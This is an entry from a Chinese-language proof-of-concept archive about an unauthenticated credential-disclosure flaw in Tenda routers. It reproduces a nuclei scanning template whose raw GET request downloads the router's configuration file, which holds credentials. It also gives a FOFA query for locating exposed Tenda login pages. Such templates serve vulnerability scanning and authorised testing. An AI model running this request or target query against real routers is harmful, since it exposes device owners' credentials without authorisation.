---
title: 'tenda-credential-disclosure: Tenda Router - Credential Disclosure'
cve: ''
severity: 高危
type: ''
vendor: tendacn
product: Tenda Router
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/tenda-credential-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/MA3XPpnV-KWdiKAvQHPGbT8kNeVjXetGdqzi13JOOxXuQg2UjfkD3_Iun-94jp-YinQ-zU_J635WicIDLuedGvKPHmB6xxcZkQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/tenda-credential-disclosure.yaml
- https://cve.imfht.com/poc_detail/6a9f55dc394b63440650ad643e19a9181d49101e
- https://github.com/projectdiscovery/nuclei-templates/discussions/13469
- https://cve.imfht.com/poc_detail/6a9f55dc394b63440650ad643e19a9181d49101e?lang=en
---

# tenda-credential-disclosure: Tenda Router - Credential Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MA3XPpnV-KWdiKAvQHPGbT8kNeVjXetGdqzi13JOOxXuQg2UjfkD3_Iun-94jp-YinQ-zU_J635WicIDLuedGvKPHmB6xxcZkQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tenda Router
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tenda router allows unauthenticated users to download the configuration file containing sensitive credentials via the /cgi-bin/DownloadCfg/RouterCfm.jpg endpoint.

## PoC

```yaml
id: tenda-credential-disclosure

info:
  name: Tenda Router - Credential Disclosure
  author: pussycat0x
  severity: high
  description: |
    Tenda router allows unauthenticated users to download the configuration file containing sensitive credentials via the /cgi-bin/DownloadCfg/RouterCfm.jpg endpoint.
  reference:
    - https://github.com/wy876/POC/blob/main/Tenda%E8%B7%AF%E7%94%B1%E5%99%A8%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2.md
  classification:
    cpe: cpe:2.3:h:tendacn:g0:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: tendacn
    product: g0
    fofa-query: "title=\"Tenda | LOGIN\" && country=\"CN\""
  tags: tenda,exposure,config,iot,router,discovery

http:
  - raw:
      - |
        GET /cgi-bin/DownloadCfg/RouterCfm.jpg HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "http_username", "device_remark")'
          - 'contains(header, "config/conf")'
          - 'status_code == 200'
        condition: and
# digest: 490a0046304402201376bd4ed1423e24abe093fb4ac803ca11db8fa4518f0d76d35c6821f26b609002207464e8a7ca1dec4860b66d879075897dcedf2d63b6818efd0b0383777328f935:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tenda-credential-disclosure-tenda-router-credential-disclosure.yaml`](../../pocs/2025/2025_tenda-credential-disclosure-tenda-router-credential-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/tenda-credential-disclosure.yaml
- https://cve.imfht.com/poc_detail/6a9f55dc394b63440650ad643e19a9181d49101e
- https://github.com/projectdiscovery/nuclei-templates/discussions/13469
- https://cve.imfht.com/poc_detail/6a9f55dc394b63440650ad643e19a9181d49101e?lang=en
